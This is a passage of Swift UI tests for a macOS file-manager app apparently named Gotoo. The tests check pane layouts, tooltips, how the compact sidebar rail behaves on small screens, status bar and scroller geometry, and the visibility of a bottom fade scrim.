        let bLeft = try #require(bottomSplit.arrangedSubviews[0] as? PaneView)
        let bRight = try #require(bottomSplit.arrangedSubviews[1] as? PaneView)
        #expect(bLeft.paneID == restored.panes[1].id)
        #expect(bRight.paneID == restored.panes[2].id)
        #expect(topPane.frame.width > bLeft.frame.width)
        #expect(abs(bLeft.frame.width - bRight.frame.width) <= 4)
        #expect(abs(topPane.frame.height - bottomSplit.frame.height) <= 4)

        // 切换为左一右二并校验视图树
        state.setActiveTabLayout(.leftOneRightTwo)
        let tab1L2R = try #require(state.activeTab)
        grid.sync(tab: tab1L2R, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()

        let outer1L2R = try #require(grid.subviews.first as? NSSplitView)
        #expect(outer1L2R.isVertical == true)
        #expect(outer1L2R.arrangedSubviews.count == 2)
        let leftPane1L2R = try #require(outer1L2R.arrangedSubviews[0] as? PaneView)
        let rightSplit1L2R = try #require(outer1L2R.arrangedSubviews[1] as? NSSplitView)
        #expect(leftPane1L2R.paneID == tab1L2R.panes[0].id)
        #expect(rightSplit1L2R.isVertical == false)
        #expect(rightSplit1L2R.arrangedSubviews.count == 2)
        let rTop = try #require(rightSplit1L2R.arrangedSubviews[0] as? PaneView)
        let rBottom = try #require(rightSplit1L2R.arrangedSubviews[1] as? PaneView)
        #expect(rTop.paneID == tab1L2R.panes[1].id)
        #expect(rBottom.paneID == tab1L2R.panes[2].id)
        #expect(leftPane1L2R.frame.height > rTop.frame.height)
        #expect(abs(rTop.frame.height - rBottom.frame.height) <= 4)
        #expect(abs(leftPane1L2R.frame.width - rightSplit1L2R.frame.width) <= 4)

        // 切换为左二右一并校验视图树
        state.setActiveTabLayout(.leftTwoRightOne)
        let tab2L1R = try #require(state.activeTab)
        grid.sync(tab: tab2L1R, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()

        let outer2L1R = try #require(grid.subviews.first as? NSSplitView)
        #expect(outer2L1R.isVertical == true)
        #expect(outer2L1R.arrangedSubviews.count == 2)
        let leftSplit2L1R = try #require(outer2L1R.arrangedSubviews[0] as? NSSplitView)
        let rightPane2L1R = try #require(outer2L1R.arrangedSubviews[1] as? PaneView)
        #expect(leftSplit2L1R.isVertical == false)
        #expect(leftSplit2L1R.arrangedSubviews.count == 2)
        let lTop = try #require(leftSplit2L1R.arrangedSubviews[0] as? PaneView)
        let lBottom = try #require(leftSplit2L1R.arrangedSubviews[1] as? PaneView)
        #expect(lTop.paneID == tab2L1R.panes[0].id)
        #expect(lBottom.paneID == tab2L1R.panes[1].id)
        #expect(rightPane2L1R.paneID == tab2L1R.panes[2].id)
        #expect(rightPane2L1R.frame.height > lTop.frame.height)
        #expect(abs(lTop.frame.height - lBottom.frame.height) <= 4)
        #expect(abs(leftSplit2L1R.frame.width - rightPane2L1R.frame.width) <= 4)

        // 切换为上二下一并校验视图树
        state.setActiveTabLayout(.topTwoBottomOne)
        let tab2T1B = try #require(state.activeTab)
        grid.sync(tab: tab2T1B, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()

        let outer2T1B = try #require(grid.subviews.first as? NSSplitView)
        #expect(outer2T1B.isVertical == false)
        #expect(outer2T1B.arrangedSubviews.count == 2)
        let topSplit = try #require(outer2T1B.arrangedSubviews[0] as? NSSplitView)
        let bottomPane = try #require(outer2T1B.arrangedSubviews[1] as? PaneView)
        #expect(topSplit.isVertical == true)
        #expect(topSplit.arrangedSubviews.count == 2)
        let tLeft = try #require(topSplit.arrangedSubviews[0] as? PaneView)
        let tRight = try #require(topSplit.arrangedSubviews[1] as? PaneView)
        #expect(tLeft.paneID == tab2T1B.panes[0].id)
        #expect(tRight.paneID == tab2T1B.panes[1].id)
        #expect(bottomPane.paneID == tab2T1B.panes[2].id)
        #expect(bottomPane.frame.width > tLeft.frame.width)
        #expect(abs(tLeft.frame.width - tRight.frame.width) <= 4)
        #expect(abs(topSplit.frame.height - bottomPane.frame.height) <= 4)

        // 最大化与还原第 3 窗格
        grid.toggleMaximize(paneID: tab2T1B.panes[2].id)
        grid.sync(tab: tab2T1B, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()
        let maximizedContentSubviews = grid.subviews.filter {
            $0 !== grid.dockOverlayViewForTesting && $0 !== grid.dualPaneHintFooterForTesting
        }
        #expect(maximizedContentSubviews.count == 1)
        #expect((maximizedContentSubviews.first as? PaneView)?.paneID == tab2T1B.panes[2].id)

        grid.toggleMaximize(paneID: tab2T1B.panes[2].id)
        grid.sync(tab: tab2T1B, alwaysShowHeaders: false, hasSidebar: true, hasPreview: true)
        grid.layoutSubtreeIfNeeded()
        #expect((grid.subviews.first as? NSSplitView)?.arrangedSubviews.count == 2)

        // 5. ToolbarView 与 CommandPaletteView 集成校验
        let toolbar = ToolbarView(frame: NSRect(x: 0, y: 0, width: 1000, height: 44))
        toolbar.sync(
            pane: tab2T1B.activePane,
            tab: tab2T1B,
            sidebarVisible: true,
            previewVisible: false,
            stashVisible: false,
            stashCount: 0
        )
        toolbar.layoutSubtreeIfNeeded()
        let toolButtons = toolbar.subviews.compactMap { $0 as? IconToolButton }
        let layoutBtn = try #require(
            toolButtons.first { $0.toolTip?.contains(GotooL10n.text("toolbar.layout", defaultValue: "Pane Layout")) == true }
        )
        let syncBtn = try #require(toolButtons.first { $0.symbolName == "arrow.left.arrow.right" })
        #expect(layoutBtn.symbolName == PaneLayout.topTwoBottomOne.symbol)
        #expect(syncBtn.isEnabled == true)
        #expect(syncBtn.isHidden == false)

        let palette = CommandPaletteView()
        palette.open(relativeTo: nil, activeEntries: [])
        palette.dismiss()
        let tripleQuery =
            GotooL10n.text("commandPalette.layout.leftOneRightTwo", defaultValue: "One left pane + two stacked right panes").contains("三分屏")
            ? "三分屏"
            : "+"
        palette.applyFilter(query: tripleQuery)
        #expect(palette.filteredCount >= 4)
        palette.applyFilter(query: "上一下二")
        #expect(palette.filteredCount == 0)
        palette.applyFilter(query: "左一右二")
        #expect(palette.filteredCount == 0)

        state.closeTab(id: restored.id, force: true)
        state.closeTab(id: tab.id, force: true)
    }

    @MainActor
    @Test("GotooTooltipController supports multiline pill sizing, trailing rail beak, and concise workspace tooltip")
    func tooltipMultilineTrailingAndWorkspaceCopy() throws {
        _ = NSApplication.shared

        let win = NSWindow(
            contentRect: NSRect(x: 80, y: 180, width: 640, height: 320),
            styleMask: [.borderless],
            backing: .buffered,
            defer: false
        )
        win.isReleasedWhenClosed = false
        defer {
            GotooTooltipController.shared.hide(immediately: true)
            win.close()
        }

        let host = NSView(frame: NSRect(x: 0, y: 0, width: 640, height: 320))
        win.contentView = host

        let railAnchor = NSView(frame: NSRect(x: 12, y: 200, width: 38, height: 28))
        let topAnchor = NSView(frame: NSRect(x: 80, y: 280, width: 68, height: 26))
        host.addSubview(railAnchor)
        host.addSubview(topAnchor)

        let ctrl = GotooTooltipController.shared

        // 1. 侧栏右置：.leading 指示喙，且不超出屏幕范围
        let screen = NSRect(x: 0, y: 0, width: 1440, height: 900)
        let trailingPlace = GotooTooltipController.computedPlacement(
            pillSize: NSSize(width: 96, height: 26),
            anchorScreenRect: NSRect(x: 12, y: 500, width: 38, height: 28),
            visibleScreenFrame: screen,
            preferredSide: .trailing
        )
        #expect(trailingPlace.beakEdge == .leading)
        #expect(trailingPlace.visualFrame.minX >= 50)
        #expect(trailingPlace.visualFrame.maxX <= screen.maxX - 8)

        ctrl.showImmediately(text: "主目录", for: railAnchor, anchorRect: railAnchor.bounds, preferredSide: .trailing)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentBeakEdge == .leading)
        #expect(ctrl.currentDisplayedText == "主目录")
        let singleHeight = ctrl.currentPanelFrame.height

        // 2. 双行提示气泡高度应自适应增高且不溢出
        ctrl.showImmediately(text: "工作区\n1 标签", for: topAnchor, anchorRect: topAnchor.bounds, preferredSide: .vertical)
        #expect(ctrl.isVisible == true)
        #expect(ctrl.currentBeakEdge == .top)
        #expect(ctrl.currentPanelFrame.height > singleHeight + 6)

        // 3. 工作区按钮悬停文案简洁单行
        let wsBtn = WorkspaceSwitcherButton(frame: NSRect(x: 0, y: 0, width: 90, height: 26))
        wsBtn.configure(title: "1/4", iconName: "square.stack.3d.up", isNamedWorkspace: true, isModified: false, changeHint: nil)
        #expect(wsBtn.toolTip == "1/4 · \(GotooL10n.text("workspace.switcher.status.synced", defaultValue: "Synced"))")
        #expect(wsBtn.toolTip?.contains("\n") == false)
    }

    @MainActor
    @Test("Small-screen MacBook 1/4 layout switches sidebar to compact rail, prevents toolbar overlap, and adapts inspector and status bar")
    func smallScreenCompactRailInspectorAndStatusBar() throws {
        let state = AppState.shared
        let origSettings = state.settings
        defer { state.updateSettings { $0 = origSettings } }

        state.updateSettings {
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
        }

        let controller = MainWindowController()
        controller.screenVisibleWidthOverrideForTesting = 1728
        let window = try #require(controller.window)
        #expect(window.minSize.width <= 720)
        #expect(window.minSize.height <= 450)

        // 1. 缩放至 MacBook 1/4 小屏尺寸 (720×450)
        window.setContentSize(NSSize(width: 720, height: 450))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        controller.toolbarView.layoutSubtreeIfNeeded()
        controller.sidebarView.layoutSubtreeIfNeeded()

        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)

        let wsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
        let backBtn = try #require(controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }.first { $0.symbolName == "chevron.left" })
        let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
        #expect(backInWin.minX >= wsInWin.maxX + 6)

        // 2. 还原至桌面常规宽度 (1240×780)，确保原侧栏宽度记忆未被 62pt 覆盖
        window.setContentSize(NSSize(width: 1240, height: 780))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        #expect(controller.sidebarView.isCompactRail == false)
        #expect(state.settings.sidebarWidth >= DesignTokens.sidebarMinWidth)

        // 3. 窄版右侧预览检查器 (200×440)
        let preview = PreviewPanelView(frame: NSRect(x: 0, y: 0, width: 200, height: 440))
        preview.layoutSubtreeIfNeeded()
        #expect(preview.isCompactInspectorMode == true)
        #expect(preview.isActionBarCompactIconOnly == true)
        #expect(preview.tagBarFittingMaxX <= preview.cardContainerWidth - 10)

        // 4. 窄版底部状态栏 (580×26)：路径栏左顶格，AI 三按钮右对齐于任务按钮左侧，各区块互不重叠；窗格底栏左侧显示目录简报，右侧显示 AI 整理
        let activePane = state.activePane ?? PaneState(currentURL: URL(fileURLWithPath: "/tmp"), viewMode: .list)
        let statusBar = StatusBarView(frame: NSRect(x: 0, y: 0, width: 580, height: 26))
        statusBar.update(pane: activePane, statusText: "已保存工作区「1/4」", activeTasks: 0, totalTasks: 0, showHidden: false)
        statusBar.layoutSubtreeIfNeeded()
        #expect(statusBar.visibleSummaryFrame == .zero)
        let pathF = statusBar.visiblePathBarFrame
        let aiClusterF = statusBar.visibleAIClusterFrame
        let msgF = statusBar.visibleMessageFrame
        let taskF = statusBar.visibleTaskButtonFrame
        let spaceF = statusBar.visibleFreeSpaceFrame
        #expect(pathF.width > 0)
        #expect(pathF.minX <= 10)
        #expect(statusBar.visibleAIInboxButtonFrame.maxX < statusBar.visibleAIDedupeButtonFrame.minX)
        #expect(statusBar.visibleAIDedupeButtonFrame.maxX < statusBar.visibleAITimelineButtonFrame.minX)
        if msgF.width > 0 {
            #expect(pathF.maxX < msgF.minX)
            #expect(msgF.maxX < aiClusterF.minX)
        } else {
            #expect(pathF.maxX < aiClusterF.minX)
        }
        #expect(aiClusterF.maxX < taskF.minX)
        if spaceF.width > 0 {
            #expect(taskF.maxX < spaceF.minX)
        }

        let paneHeader = PaneHeaderBar(frame: NSRect(x: 0, y: 0, width: 580, height: DesignTokens.paneHeaderHeight))
        paneHeader.configure(
            url: URL(fileURLWithPath: "/tmp"),
            canBack: false,
            canForward: false,
            isActive: true,
            isMultiPane: false,
            isMaximized: false,
            syncOn: false,
            hasSelection: false,
            itemSummary: "5 项",
            canShowAIOrganize: true
        )
        paneHeader.updateFolderBrief(
            FolderBrief(
                directoryURL: URL(fileURLWithPath: "/tmp"),
                summaryText: "含 5 个文件 · 近 7 天更新 2 项",
                totalCount: 5,
                recentCount: 2,
                visualDuplicateHintCount: 0,
                topCategories: [("文档", 5)]
            ))
        paneHeader.layoutSubtreeIfNeeded()
        #expect(
            paneHeader.visibleStatsTextForTesting
                == String(
                    format: GotooL10n.text("statusBar.brief.recent7Days", defaultValue: "%d items · %d in last 7 days"),
                    5,
                    2
                )
        )
        #expect(paneHeader.visibleStatsLabelFrame.maxX < paneHeader.visibleAIOrganizeButtonFrame.minX)
    }

    @MainActor
    @Test("Inspector and terminal innerRimFrame tracks resizes, header segmented aligns, tag bar disables on empty, and compact rail/hover reset cleanly")
    func uiPolishInnerRimHeaderHoverAndCompactRailGeometry() {
        func findFirst<T: NSView>(ofType type: T.Type, in root: NSView, matching: (T) -> Bool = { _ in true }) -> T? {
            if let match = root as? T, matching(match) { return match }
            for sub in root.subviews {
                if let found = findFirst(ofType: type, in: sub, matching: matching) { return found }
            }
            return nil
        }

        // 1. PreviewPanelView & EmbeddedTerminalPanelView 多次缩放后 innerRimFrame 与 cardContainerBounds 严格对齐
        let preview = PreviewPanelView(frame: NSRect(x: 0, y: 0, width: 200, height: 440))
        preview.disableLiveQuickLookView = true
        let terminal = EmbeddedTerminalPanelView(frame: NSRect(x: 0, y: 0, width: 200, height: 440))

        for size in [NSSize(width: 200, height: 440), NSSize(width: 320, height: 560), NSSize(width: 210, height: 480)] {
            preview.frame = NSRect(origin: .zero, size: size)
            preview.layoutSubtreeIfNeeded()
            let expectedPreviewRim = preview.cardContainerBounds.insetBy(dx: 0.75, dy: 0.75)
            #expect(abs(preview.innerRimFrame.minX - expectedPreviewRim.minX) <= 0.5)
            #expect(abs(preview.innerRimFrame.minY - expectedPreviewRim.minY) <= 0.5)
            #expect(abs(preview.innerRimFrame.width - expectedPreviewRim.width) <= 0.5)
            #expect(abs(preview.innerRimFrame.height - expectedPreviewRim.height) <= 0.5)

            terminal.frame = NSRect(origin: .zero, size: size)
            terminal.layoutSubtreeIfNeeded()
            let expectedTermRim = terminal.cardContainerBounds.insetBy(dx: 0.75, dy: 0.75)
            #expect(abs(terminal.innerRimFrame.minX - expectedTermRim.minX) <= 0.5)
            #expect(abs(terminal.innerRimFrame.minY - expectedTermRim.minY) <= 0.5)
            #expect(abs(terminal.innerRimFrame.width - expectedTermRim.width) <= 0.5)
            #expect(abs(terminal.innerRimFrame.height - expectedTermRim.height) <= 0.5)
        }

        // 2. RightPanelContainerView 不再渲染顶部切换器，直接全尺寸承载检查器与终端面板
        let containerPreview = PreviewPanelView(frame: .zero)
        containerPreview.disableLiveQuickLookView = true
        let containerTerminal = EmbeddedTerminalPanelView(frame: .zero)
        let container = RightPanelContainerView(
            previewPanel: containerPreview,
            terminalPanel: containerTerminal,
            frame: NSRect(x: 0, y: 0, width: 320, height: 560)
        )
        container.layoutSubtreeIfNeeded()
        #expect(findFirst(ofType: GotooSegmentedPill.self, in: container) == nil)
        #expect(containerPreview.frame == container.bounds)
        #expect(containerTerminal.frame == container.bounds)

        // 3. 检查器空态时标签栏按钮禁用，选中项目后恢复启用
        let tagStack = findFirst(ofType: NSStackView.self, in: preview) { stack in
            stack.orientation == .horizontal && stack.arrangedSubviews.contains { $0 is GotooHoverButton }
        }
        #expect(tagStack != nil)
        let tagButtons = tagStack?.arrangedSubviews.compactMap { $0 as? NSButton } ?? []
        #expect(!tagButtons.isEmpty)
        preview.setEntries([])
        #expect(preview.isHeaderVisible == false)
        #expect(tagButtons.allSatisfy { !$0.isEnabled })
        let sampleEntry = FileEntry(
            url: URL(fileURLWithPath: "/tmp/sample.txt"),
            name: "sample.txt",
            isDirectory: false,
            fileSize: 128,
            modificationDate: Date(),
            creationDate: Date(),
            localizedKind: "文本文档"
        )
        preview.setEntries([sampleEntry])
        #expect(preview.isHeaderVisible == true)
        #expect(tagButtons.allSatisfy { $0.isEnabled })

        // 4. SidebarView 紧凑栏隐藏分组文字标签（仅保留分割线），且 RowView.prepareForReuse() 清空悬停态
        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: DesignTokens.sidebarCompactRailWidth, height: 480))
        let sec1 = SidebarNode(
            id: "sec-fav",
            kind: .section,
            title: "个人收藏",
            children: [SidebarNode(id: "loc-1", kind: .location, title: "主目录", iconName: "house", path: "/tmp")]
        )
        let sec2 = SidebarNode(
            id: "sec-ai",
            kind: .section,
            title: "AI 空间",
            children: [SidebarNode(id: "loc-2", kind: .location, title: "工作台", iconName: "tray", path: "/var")]
        )
        sidebar.setCompactRail(true)
        sidebar.setNodes([sec1, sec2])
        sidebar.layoutSubtreeIfNeeded()

        let outline = findFirst(ofType: NSOutlineView.self, in: sidebar)
        #expect(outline != nil)
        if let outline {
            let sec2Row = outline.row(forItem: sec2)
            #expect(sec2Row >= 0)
            #expect(outline.rect(ofRow: sec2Row).height == 13 + outline.intercellSpacing.height)
            let sec2Cell = outline.view(atColumn: 0, row: sec2Row, makeIfNecessary: true) as? SidebarCellView
            sec2Cell?.layoutSubtreeIfNeeded()
            let sec2Title = sec2Cell?.subviews.compactMap { $0 as? NSTextField }.first { !$0.isHidden }
            #expect(sec2Title == nil)
        }

        let sidebarRow = SidebarRowView(frame: NSRect(x: 0, y: 0, width: 120, height: 28))
        sidebarRow.isHovered = true
        sidebarRow.prepareForReuse()
        #expect(sidebarRow.isHovered == false)

        let listRow = FileListRowView(frame: NSRect(x: 0, y: 0, width: 300, height: 26))
        listRow.isHovered = true
        listRow.prepareForReuse()
        #expect(listRow.isHovered == false)
    }

    @MainActor
    @Test("GotooSlimScroller and GotooScrollView enforce thin overlay scrollers without stealing compact rail width")
    func slimOverlayScrollersAcrossViewsAndCompactRail() {
        func findFirst<T: NSView>(ofType type: T.Type, in root: NSView) -> T? {
            if let match = root as? T { return match }
            for sub in root.subviews {
                if let found = findFirst(ofType: type, in: sub) { return found }
            }
            return nil
        }

        #expect(GotooSlimScroller.isCompatibleWithOverlayScrollers == true)
        #expect(GotooSlimScroller.scrollerWidth(for: .regular, scrollerStyle: .overlay) <= 8)
        #expect(GotooSlimScroller.scrollerWidth(for: .regular, scrollerStyle: .legacy) <= 8)

        let sidebar = SidebarView(frame: NSRect(x: 0, y: 0, width: DesignTokens.sidebarCompactRailWidth, height: 240))
        let items = (0..<12).map { idx in
            SidebarNode(id: "loc-\(idx)", kind: .location, title: "Item \(idx)", iconName: "folder", path: "/tmp")
        }
        sidebar.setCompactRail(true)
        sidebar.setNodes([SidebarNode(id: "sec-fav", kind: .section, title: "收藏", children: items)])
        sidebar.layoutSubtreeIfNeeded()

        let sidebarScroll = findFirst(ofType: GotooScrollView.self, in: sidebar)
        #expect(sidebarScroll != nil)
        if let sidebarScroll {
            #expect(sidebarScroll.scrollerStyle == .overlay)
            #expect(sidebarScroll.autohidesScrollers == true)
            #expect(sidebarScroll.verticalScroller is GotooSlimScroller)
            #expect(abs(sidebarScroll.contentSize.width - DesignTokens.sidebarCompactRailWidth) <= 0.5)
            let slim = sidebarScroll.verticalScroller as? GotooSlimScroller
            #expect((slim?.restingKnobThickness ?? 99) <= 3.5)
        }

        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 420, height: 320))
        listView.layoutSubtreeIfNeeded()
        let listScroll = findFirst(ofType: GotooScrollView.self, in: listView)
        #expect(listScroll?.scrollerStyle == .overlay)
        #expect(listScroll?.autohidesScrollers == true)
        #expect(listScroll?.verticalScroller is GotooSlimScroller)

        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 420, height: 320))
        iconsView.layoutSubtreeIfNeeded()
        let iconsScroll = findFirst(ofType: GotooScrollView.self, in: iconsView)
        #expect(iconsScroll?.scrollerStyle == .overlay)
        #expect(iconsScroll?.autohidesScrollers == true)
        #expect(iconsScroll?.verticalScroller is GotooSlimScroller)

        let colsView = FileColumnsView(frame: NSRect(x: 0, y: 0, width: 420, height: 320))
        colsView.layoutSubtreeIfNeeded()
        let colsScroll = findFirst(ofType: GotooScrollView.self, in: colsView)
        #expect(colsScroll?.scrollerStyle == .overlay)
        #expect(colsScroll?.autohidesScrollers == true)
        #expect(colsScroll?.horizontalScroller is GotooSlimScroller)

        let preview = PreviewPanelView(frame: NSRect(x: 0, y: 0, width: 280, height: 480))
        preview.disableLiveQuickLookView = true
        preview.layoutSubtreeIfNeeded()
        let previewCodeScroll = findFirst(ofType: GotooScrollView.self, in: preview)
        #expect(previewCodeScroll?.scrollerStyle == .overlay)
        #expect(previewCodeScroll?.autohidesScrollers == true)
        #expect(previewCodeScroll?.verticalScroller is GotooSlimScroller)
    }

    @MainActor
    @Test("File views reserve bottom 6pt safe inset and toggle BottomFadeScrimView based on scroll overflow")
    func bottomSafeInsetAndFadeScrimVisibility() {
        func findFirst<T: NSView>(ofType type: T.Type, in root: NSView) -> T? {
            if let match = root as? T { return match }
            for sub in root.subviews {
                if let found = findFirst(ofType: type, in: sub) { return found }
            }
            return nil
        }

        let listView = FileListView(frame: NSRect(x: 0, y: 0, width: 420, height: 220))
        listView.layoutSubtreeIfNeeded()
        let listScroll = findFirst(ofType: GotooScrollView.self, in: listView)
        let listScrim = findFirst(ofType: BottomFadeScrimView.self, in: listView)
        #expect(listScroll?.frame.minY == 6)
        #expect(listScrim != nil)
        #expect(listScrim?.hitTest(NSPoint(x: 10, y: 4)) == nil)

        let iconsView = FileIconsView(frame: NSRect(x: 0, y: 0, width: 420, height: 220))
        iconsView.layoutSubtreeIfNeeded()
        let iconsScroll = findFirst(ofType: GotooScrollView.self, in: iconsView)
        let iconsScrim = findFirst(ofType: BottomFadeScrimView.self, in: iconsView)
        #expect(iconsScroll?.frame.minY == 6)
        #expect(iconsScrim != nil)
        #expect(iconsScrim?.hitTest(NSPoint(x: 10, y: 4)) == nil)

        func makeEntries(_ count: Int) -> [FileEntry] {
            (0..<count).map { idx in
                FileEntry(
                    url: URL(fileURLWithPath: "/tmp/item-\(idx)"),
                    name: "item-\(idx)",
                    isDirectory: true,
                    modificationDate: Date(),
                    creationDate: Date(),
                    localizedKind: "文件夹"
                )
            }
        }

        listView.setEntries(makeEntries(2), sortKey: .name, ascending: true)
        listView.layoutSubtreeIfNeeded()
        #expect(listScrim?.isHidden == true)

        listView.setEntries(makeEntries(24), sortKey: .name, ascending: true)
        listView.layoutSubtreeIfNeeded()
        #expect(listScrim?.isHidden == false)
    }

    @MainActor
    @Test("BottomFadeScrimView enforces height guard, nil provider, 1.0pt overflow boundary, bounds notifications, and clean reattach")
    func bottomFadeScrimViewVisibilityAndObservation() {
        @MainActor
        final class ProviderState {
            var contentHeight: CGFloat?
            var callCount = 0

            init(contentHeight: CGFloat? = 240) {
                self.contentHeight = contentHeight
            }
        }

        let scrim = BottomFadeScrimView(frame: NSRect(x: 0, y: 0, width: 200, height: 16))
        let scrollView = NSScrollView(frame: NSRect(x: 0, y: 0, width: 200, height: 100))
        scrollView.borderType = .noBorder
        let docView = NSView(frame: NSRect(x: 0, y: 0, width: 200, height: 240))
        scrollView.documentView = docView
        scrollView.layoutSubtreeIfNeeded()

        let firstState = ProviderState(contentHeight: 240)
        scrim.attach(to: scrollView) {
            firstState.callCount += 1
            return firstState.contentHeight
        }
        #expect(scrollView.contentView.postsBoundsChangedNotifications == true)
        #expect(scrim.isHidden == false)

        // Height <= 20 guard hides the scrim even when content overflows.
        scrollView.frame = NSRect(x: 0, y: 0, width: 200, height: 20)
        scrollView.layoutSubtreeIfNeeded()
        scrim.refreshVisibility()
        #expect(scrim.isHidden == true)

        scrollView.frame = NSRect(x: 0, y: 0, width: 200, height: 100)
        scrollView.layoutSubtreeIfNeeded()
        scrim.refreshVisibility()
        #expect(scrim.isHidden == false)

        // Returning nil from contentMaxY hides the scrim.
        firstState.contentHeight = nil
        scrim.refreshVisibility()
        #expect(scrim.isHidden == true)

        // Exact 1.0pt overflow threshold: <= 1.0 hides, > 1.0 shows.
        let visibleMaxY = scrollView.contentView.bounds.maxY
        firstState.contentHeight = visibleMaxY + 1.0
        scrim.refreshVisibility()
        #expect(scrim.isHidden == true)

        firstState.contentHeight = visibleMaxY + 1.1
        scrim.refreshVisibility()
        #expect(scrim.isHidden == false)

        // Bounds change notifications update visibility automatically.
        firstState.contentHeight = 240
        scrim.refreshVisibility()
        #expect(scrim.isHidden == false)
        scrollView.contentView.scroll(to: NSPoint(x: 0, y: 140))
        scrollView.reflectScrolledClipView(scrollView.contentView)
        #expect(scrim.isHidden == true)

        scrollView.contentView.scroll(to: NSPoint(x: 0, y: 0))
        scrollView.reflectScrolledClipView(scrollView.contentView)
        #expect(scrim.isHidden == false)

        // Reattaching to the same scroll view does not register duplicate observers.
        let reattachSameState = ProviderState(contentHeight: 240)
        scrim.attach(to: scrollView) {
            reattachSameState.callCount += 1
            return reattachSameState.contentHeight
        }
        reattachSameState.callCount = 0
        NotificationCenter.default.post(
            name: NSView.boundsDidChangeNotification,
            object: scrollView.contentView
        )
        #expect(reattachSameState.callCount == 1)

        // Reattaching to a different scroll view detaches the previous clip view observer.
        let secondScrollView = NSScrollView(frame: NSRect(x: 0, y: 0, width: 200, height: 100))
        secondScrollView.borderType = .noBorder
        let secondDocView = NSView(frame: NSRect(x: 0, y: 0, width: 200, height: 240))
        secondScrollView.documentView = secondDocView
        secondScrollView.layoutSubtreeIfNeeded()

        let secondState = ProviderState(contentHeight: 240)
        scrim.attach(to: secondScrollView) {
            secondState.callCount += 1
            return secondState.contentHeight
        }
        secondState.callCount = 0
        NotificationCenter.default.post(
            name: NSView.boundsDidChangeNotification,
            object: scrollView.contentView
        )
        #expect(secondState.callCount == 0)

        NotificationCenter.default.post(
            name: NSView.boundsDidChangeNotification,
            object: secondScrollView.contentView
        )
        #expect(secondState.callCount == 1)
    }

    @MainActor
    @Test("Small-screen compact rail allows dragging right to expand full sidebar and dragging back to collapse")
    func compactWindowSidebarDragExpandAndCollapse() throws {
        let state = AppState.shared
        let origSettings = state.settings
        defer { state.updateSettings { $0 = origSettings } }

        state.updateSettings {
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
        }

        let controller = MainWindowController()
        let window = try #require(controller.window)

        // 1. 缩放至小屏 720×450，初始进入紧凑图标栏，但允许向右拖拽至至少 sidebarMinWidth
        window.setContentSize(NSSize(width: 720, height: 450))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(abs(controller.sidebarView.frame.width - DesignTokens.sidebarCompactRailWidth) <= 2)

        let maxAllowed = controller.splitView(controller.mainSplitView, constrainMaxCoordinate: 400, ofSubviewAt: 0)
        #expect(maxAllowed >= DesignTokens.sidebarMinWidth)

        // 2. 向右拖拽展开至 210pt：自动切回完整侧栏内容且工具栏与工作区按钮不重叠
        controller.mainSplitView.setPosition(210, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        controller.toolbarView.layoutSubtreeIfNeeded()
        controller.sidebarView.layoutSubtreeIfNeeded()
        #expect(controller.sidebarView.frame.width >= 200)
        #expect(controller.sidebarView.isCompactRail == false)

        let wsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
        let backBtn = try #require(controller.toolbarView.subviews.compactMap { $0 as? IconToolButton }.first { $0.symbolName == "chevron.left" })
        let backInWin = controller.toolbarView.convert(backBtn.frame, to: nil)
        #expect(backInWin.minX >= wsInWin.maxX + 6)

        // 3. 向左拖回 62pt：自动折叠回紧凑图标栏，同时不覆盖桌面侧栏宽度记忆
        controller.mainSplitView.setPosition(DesignTokens.sidebarCompactRailWidth, ofDividerAt: 0)
        controller.mainSplitView.layoutSubtreeIfNeeded()
        #expect(controller.sidebarView.isCompactRail == true)
        #expect(state.settings.sidebarWidth == 224)
    }

    @MainActor
    @Test("Traffic-light sidebar zoom button sits right of traffic lights and toggles optimal sidebar width")
    func sidebarZoomButtonPlacementAndOptimalWidthToggle() throws {
        let state = AppState.shared
        let origSettings = state.settings
        defer { state.updateSettings { $0 = origSettings } }

        state.updateSettings {
            $0.showSidebar = true
            $0.sidebarWidth = 224
            $0.sidebarCompactRail = false
            $0.showPreview = true
            $0.previewWidth = 280
        }

        let controller = MainWindowController()
        controller.screenVisibleWidthOverrideForTesting = 1728
        let window = try #require(controller.window)
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()

        // 1. 位于交通灯正右侧、工作区按钮左侧，且垂直中心与交通灯对齐
        let zoomBtn = try #require(window.standardWindowButton(.zoomButton))
        let zoomInWin = zoomBtn.convert(zoomBtn.bounds, to: nil)
        let sbBtnInWin = controller.sidebarZoomButton.convert(controller.sidebarZoomButton.bounds, to: nil)
        let wsInWin = controller.workspaceSwitcher.convert(controller.workspaceSwitcher.bounds, to: nil)
        #expect(controller.sidebarZoomButton.symbolName == "sidebar.left")
        #expect(sbBtnInWin.minX > zoomInWin.maxX)
        #expect(sbBtnInWin.maxX < wsInWin.minX)
        #expect(abs(sbBtnInWin.midY - zoomInWin.midY) <= 1.0)

        // 2. 小屏 720×450 下点按：在最佳宽度与 62pt 紧凑图标栏间切换且不重叠，悬浮提示精简
        window.setContentSize(NSSize(width: 720, height: 450))
        window.layoutIfNeeded()
        controller.layoutWindowSubtree()
